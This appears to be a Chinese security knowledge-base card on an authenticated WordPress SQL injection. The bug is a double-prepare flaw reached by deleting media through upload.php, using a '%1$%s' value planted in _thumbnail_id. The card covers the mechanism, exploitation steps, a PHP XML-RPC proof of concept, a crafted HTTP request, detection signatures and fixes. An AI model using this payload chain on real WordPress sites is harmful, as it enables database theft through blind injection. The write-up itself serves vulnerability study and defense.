---
id: web-generic-sqli-wordpress-author-upload-media-delete-double-prepare-thumbnail-id
title: WordPress author 权限经 wp-admin/upload.php action=delete 触发 delete_metadata double prepare SQL 注入：%1$%s 载荷预置在 _thumbnail_id（XML-RPC ≤4.7.4 或 Importer 插件），media 参数经 %d 尽力转换后盲注
type: scenario
domain: web
path: web/generic/sqli
technique: wordpress-author-upload-media-delete-double-prepare-thumbnail-id
tags:
- web
- sqli
- wordpress
- wpdb
- prepare
- format-string
- vsprintf
- double-prepare
- meta
- admin
- author
- blind
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1507
  verified_at: '2026-12-22T05:41:29+08:00'
  notes: 已对照原文（译文）核对：prepare 对 %s 加引号后 vsprintf 的 argument swapping（%1$%s 经改写后带出单引号）、delete_metadata delete_all 分支 double prepare、upload.php action=delete 经 wp_delete_attachment 到 delete_metadata(post, null, _thumbnail_id, $post_id, true)、%d 尽力转换、XML-RPC ≤4.7.4 meta_input 与 Importer 两条载荷预置路、mode=list 为译者所加、无回显需盲注、实测 SQL 均与原文一致。修正：变体与关联中指向已删除卡（已并入 web-generic-sqli-wordpress-double-prepare-meta-value-percent-s）的失效 wikilink 改为纯文字描述，staging 草稿与 dedup_review 已同步。dedup：仅自身 duplicate，无 likely_duplicate；与 meta-value-percent-s（%s 偷渡 + meta_key 数组展开）及 wpdb-prepare-vsprintf-positional-c-arg（输入进 $query 端）机制/入口不同，差异成立。未设 affected_versions（原文无受影响区间声明，仅 XML-RPC post meta 校验缺失于 ≤4.7.4）。
url: /docs/web/generic/sqli/web-generic-sqli-wordpress-author-upload-media-delete-double-prepare-thumbnail-id/
draft: false
kb_aliases:
- WordPress 后台 SQL注入
- upload.php action=delete 注入
- media delete SQL注入
- _thumbnail_id 投稿元数据注入
- wp.editPost meta_input 注入
- WordPress Importer 改元数据
- wp_delete_attachment 注入
- prepare 格式化字符串 WordPress 注入
- author 权限 SQL注入
---

## 一句话结论

WordPress 后台（author 及以上）在「媒体」页删除附件时，`wp-admin/upload.php?action=delete&media=<id>` 的 `media` 参数被当成附件 ID 传给 `wp_delete_attachment()`，后者对 `_thumbnail_id` 调 `delete_metadata('post', null, '_thumbnail_id', $post_id, true)`；`$delete_all=true` 分支里 `$meta_value` 被 `$wpdb->prepare()` 二次格式化（先把内层 `prepare(" AND meta_value = %s", $meta_value)` 的结果 `$value_clause` 拼进外层 `prepare("SELECT ... WHERE meta_key = %s $value_clause", $meta_key)`）。预先让 `_thumbnail_id` 的值成为 `5 %1$%s hello` 后，外层把 `%s` 改写成 `'%s'`，与 `%1$` 组成 `%1$'%s'`，vsprintf 后单引号被带进 SQL、其后的 `hello` 段成为裸 SQL（原文实测：`... AND meta_value = '5 _thumbnail_id' hello`）。载荷预置有两条路：XML-RPC `wp.editPost` 的 `meta_input`（WordPress ≤ 4.7.4 缺 post meta 校验）或 WordPress Importer 插件导出改后导入（所有版本）；无错误回显，需盲注。

## 原理

- **prepare 的机制**：`wp-includes/wp-db.php::prepare()` 把 query 里的 `%s` 经 `preg_replace('|(?<!%)%s|', "'%s'", $query)` 改成 `'%s'`，对实参 `escape_by_ref` 转义后 `@vsprintf($query, $args)`；若 `$args[0]` 是数组会被展开成多个参数（参数覆盖）。sprintf 支持位置参数（argument swapping，如 `%1$s`），`%1$%s` 里的 `%s` 前面是 `$` 不是 `%`，不会被 `(?<!%)` 跳过。
- **delete_metadata 的 double prepare**（`wp-includes/meta.php`）：
  - 前半段：`$query .= $wpdb->prepare(" AND meta_value = %s", $meta_value);` 然后 `get_col($query)`；`if (!count($meta_ids)) return false;` —— 所以 `$meta_value` 必须先存在于数据库，否则函数提前返回。
  - `$delete_all == true` 时：
    ```php
    $value_clause = $wpdb->prepare( " AND meta_value = %s", $meta_value );
    $object_ids = $wpdb->get_col( $wpdb->prepare(
        "SELECT $type_column FROM $table WHERE meta_key = %s $value_clause", $meta_key ) );
    ```
    内层 prepare 的返回值 `$value_clause` 被当成外层 prepare 格式串的一部分，内层结果里残留的 `%` 会被第二次当格式令牌解析。
- **`%1$%s` 逃逸（原文）**：`$meta_value = '5 %1$%s hello'` → 内层输出 ` AND meta_value = '5 %1$%s hello'` → 外层 query 中所有 `%s` 被改写成 `'%s'`，其中 `%1$%s` 变成 `%1$'%s'` → vsprintf 后变成 `$arg[1]` 加一个引号（原文表述；译者不确定是否 `$arg[0]`），实际 SQL 为 `... WHERE meta_key = '_thumbnail_id' AND meta_value = '5 _thumbnail_id' hello`：`'5 _thumbnail_id'` 成为完整字符串字面量，后面的 `hello` 落到 SQL 层（原文用 `hello` 验证，把它换成 SQL 片段即可注入）。
- **入口链**：`wp-admin/upload.php` 的 `case 'delete':` 循环 `(array) $post_ids`（来自 `$_REQUEST`）逐个 `wp_delete_attachment($post_id_del)`（先 `current_user_can('delete_post', ...)`）；`wp_delete_attachment($post_id)` 先 `$wpdb->get_row($wpdb->prepare("SELECT * FROM $wpdb->posts WHERE ID = %d", $post_id))`（必须存在该行），随后 `delete_metadata( 'post', null, '_thumbnail_id', $post_id, true );`。
- **`%d` 的尽力转换**：`$post_id` 取自 `$_REQUEST`，`media=5 %1$%s hello` 在 PHP 转 int 时尽力转成 `5`，只要 5 号附件存在就能通过 `ID = %d` 那步，原始字符串继续进入 delete_metadata。
- **权限面**：author 能上传图片、给文章设精选图片（会建 `_thumbnail_id`）、在后台媒体页删除自己的附件，所以 author 即可打这个后台注入（原文以 author 权限演示）。
- **为什么先要「把载荷存进数据库」**：`delete_metadata` 前半段的 `get_col(" AND meta_value = %s")` 查不到就 return false，所以得先让 `_thumbnail_id` 的值变成 `5 %1$%s hello`——这正是所谓「参数覆盖」之外需要的另一块拼图。

## 触发条件

- WordPress（原文 2017 年 9 月，对应 4.7.x–4.8.x 时代版本；文中明确指出 XML-RPC 的 post meta 校验缺失存在于 WordPress ≤ 4.7.4，4.7.5 补上）。
- 攻击者有 author 及以上账号（能上传图片、设精选图片、进后台媒体页）。
- 能把 `_thumbnail_id` 设为含 `%1$%s` 的字符串：
  - WordPress ≤ 4.7.4：XML-RPC `wp.editPost` 的 `meta_input`；
  - 装有 WordPress Importer 插件的任意版本：导出元数据、修改后导入。
- `media` 里前缀的数字要对应一个真实存在的附件 ID（`%d` 尽力转换）。
- 请求需带 upload.php 页面源码中的 `_wpnonce`；译者实测需追加 `mode=list`，否则 SQL 不执行。
- 无报错回显 → 只能用盲注取数据。

## 利用步骤

1. 以 author 权限登录 WordPress。
2. 上传一张图片并记下图片 ID（原文例 5）。
3. 创建文章、把该图片设为精选图片（Featured Image），这会生成 `_thumbnail_id` 元数据；记下文章 ID（原文例 6）。
4. 把 `_thumbnail_id` 改成 `5 %1$%s hello`：
   - 方法 A（WordPress ≤ 4.7.4）：XML-RPC `wp.editPost` 的 `meta_input`（PoC 见下）；
   - 方法 B（任意版本）：WordPress Importer 插件导出对应元数据，改完再导入。
5. 打开 `/wp-admin/upload.php`，从页面源码取 `_wpnonce`。
6. 发起请求：`/wp-admin/upload.php?_wpnonce=<nonce>&action=delete&media=5%20%251%24%25s%20hello&mode=list`。
7. 观察执行的 SQL `SELECT post_id FROM wp_postmeta WHERE meta_key = '_thumbnail_id' AND meta_value = '5 _thumbnail_id' hello`，把 `hello` 换成注入片段（无回显，用盲注）。

## PoC

用 XML-RPC 设置 `_thumbnail_id`（WordPress ≤ 4.7.4）：

```php
$usr = 'author';
$pwd = 'author';
$xmlrpc = 'http://local.target/xmlrpc.php';
$client = new IXR_Client($xmlrpc);
$content = array("ID" => 6, 'meta_input' => array("_thumbnail_id" => "5 %1$%s hello"));
$res = $client->query('wp.editPost', 0, $usr, $pwd, 6 /*post_id*/, $content);
```

触发删除（`_wpnonce` 取自 upload.php 页面源码，`5%20%251%24%25s%20hello` 是 `5 %1$%s hello` 的 URL 编码）：

```http
GET /wp-admin/upload.php?_wpnonce=<nonce>&action=delete&media=5%20%251%24%25s%20hello&mode=list HTTP/1.1
Host: local.target
Cookie: <author 会话>
```

执行的 SQL：

```sql
SELECT post_id FROM wp_postmeta WHERE meta_key = '_thumbnail_id' AND meta_value = '5 _thumbnail_id' hello
```

## 变体与关联

- `%1$%s` 位置参数逃逸的通用机制（只有 delete_metadata 抽象调用路径与符号 PoC，没有真实入口；原独立机制卡已按同链并入下条 [[web-generic-sqli-wordpress-double-prepare-meta-value-percent-s]]）：本卡给出真实可利用入口（upload.php 媒体删除 → wp_delete_attachment → `_thumbnail_id`）以及载荷预置的两条路，是其利用路线补充。
- [[web-generic-sqli-wordpress-double-prepare-meta-value-percent-s]]：同 delete_all 分支的另一 payload（`%s` 偷渡 + `$meta_key` 传数组展开）。
- [[web-generic-sqli-wordpress-wpdb-prepare-vsprintf-positional-c-arg]]：用户输入直接进入 prepare 的 `$query` 端（`%1$s` / `%1$c`）。
- [[web-generic-sqli-wordpress-482-patch-width-token-escape-arg-shift-d]]：4.8.2 初版补丁把 `%4s` 转义成字面量导致 `%d` 参数错位。
- 变体：`media` 参数用「数字 + 空格 + 载荷」满足 `%d` 尽力转换；`$meta_value` 尾段 `hello` 可换成任意 SQL；XML-RPC `meta_input` 的校验缺失（≤ 4.7.4）本身可用来预置 meta。

## 检测与防御

- **升级**：升级到修复 double prepare 的 WordPress 版本（4.8.3 及后续的 placeholder 处理）；XML-RPC 的 meta 校验收紧在 4.7.5。
- **代码**：不要把 `$wpdb->prepare()` 的返回值再拼进另一次 `prepare()` 的格式串（double prepare 是根因）；`prepare` 的 query 端只允许常量。
- **检测**：请求参数中出现 `%1$`、`%s`、`%1$%s` 等 sprintf 令牌（尤其 `media=`、`action=delete`）；upload.php 删除请求的 `media` 不是纯数字；SQL 日志出现 `meta_value = '5 _thumbnail_id'` 这类异常引号结构。
- **访问控制**：限制 author 的媒体管理权限；在不需要时禁用 XML-RPC，并拒绝 `meta_input` 改 `_thumbnail_id`；谨慎安装 Importer 类插件。
